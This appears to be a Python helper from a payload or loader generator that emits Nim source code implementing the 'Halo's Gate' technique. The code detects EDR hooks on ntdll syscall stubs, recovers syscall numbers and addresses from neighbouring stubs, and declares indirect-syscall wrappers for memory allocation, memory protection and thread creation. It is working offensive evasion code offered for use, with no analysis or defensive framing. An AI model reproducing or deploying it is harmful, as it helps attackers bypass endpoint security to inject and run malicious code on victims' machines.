
def halos_gate():
    return"""

{.passC:"-masm=intel".}
{.passL: "modules/halocall.obj".}

var NtAllocateVirtualMemorySSN* {.exportc.}: uint32
var NtProtectVirtualMemorySSN* {.exportc.}: uint32
var NtCreateThreadExSSN* {.exportc.}: uint32
var NtAllocateVirtualMemoryAddress* {.exportc.}: pointer
var NtProtectVirtualMemoryAddress* {.exportc.}: pointer
var NtCreateThreadExAddress* {.exportc.}: pointer

proc ft_NtAllocateVirtualMemoryHalo(
    processHandle: HANDLE,
    baseAddress: ptr PVOID,
    zeroBits: ULONG_PTR,
    regionSize: ptr SIZE_T,
    allocationType: ULONG,
    protect: ULONG
): NTSTATUS {.cdecl, importc.}

proc ft_NtProtectVirtualMemoryHalo(
    processHandle: HANDLE,
    baseAddress: ptr pointer,
    regionSize: ptr SIZE_T,
    newProtect: ULONG,
    oldProtect: ptr ULONG
): NTSTATUS {.cdecl, importc.}

proc ft_NtCreateThreadExHalo(
    hThread: ptr HANDLE,
    desiredAccess: ULONG,
    objAttr: pointer,
    processHandle: HANDLE,
    startRoutine: pointer,
    argument: pointer,
    createFlags: ULONG,
    zeroBits: SIZE_T,
    stackSize: SIZE_T,
    maxStackSize: SIZE_T,
    attrList: pointer
): NTSTATUS {.cdecl, importc.}

proc is_stub_hooked(p: ptr UncheckedArray[byte]): bool =
    # Un stub Nt sain commence toujours par : 4C 8B D1 B8
    if p[0] != 0x4C or p[1] != 0x8B or p[2] != 0xD1 or p[3] != 0xB8:
        return true
    return false

proc extract_syscall_id(p: ptr UncheckedArray[byte]): uint32 =
    return uint32(p[4]) or
        (uint32(p[5]) shl 8) or
        (uint32(p[6]) shl 16) or
        (uint32(p[7]) shl 24)

proc find_syscall_addr(base: pointer): pointer =
    let p = cast[ptr UncheckedArray[byte]](base)
    for i in 0 ..< 64:
        if p[i] == 0x0F and p[i+1] == 0x05:
            return cast[pointer](cast[uint64](base) + uint64(i))
    return nil

proc ft_halo_gate(ft_func: string, search_range: int = 20): (uint32, pointer) =
    let hNtdll = GetModuleHandleA("ntdll.dll")
    if hNtdll == 0:
        return (0, nil)

    let target = GetProcAddress(hNtdll, ft_func)
    if target == nil:
        return (0, nil)

    let base = cast[ptr UncheckedArray[byte]](target)

    # Cas sans hook
    if not is_stub_hooked(base):
        let id = extract_syscall_id(base)
        let address = find_syscall_addr(target)
        return (id, address)

    # Cas avec hook
    for i in 1 .. search_range:
        # ---- scan vers le bas ----
        let down = cast[pointer](cast[uint64](target) - uint64(i * 0x20))
        let pDown = cast[ptr UncheckedArray[byte]](down)

        if not is_stub_hooked(pDown):
            let id = extract_syscall_id(pDown)
            let realId = id + uint32(i)
            let address = find_syscall_addr(down)
            return (realId, address)

        # ---- scan vers le haut ----
        let up = cast[pointer](cast[uint64](target) + uint64(i * 0x20))
        let pUp = cast[ptr UncheckedArray[byte]](up)

        if not is_stub_hooked(pUp):
            let id = extract_syscall_id(pUp)
            let realId = id - uint32(i)
            let address = find_syscall_addr(up)
            return (realId, address)
    
    return (0, nil)
"""
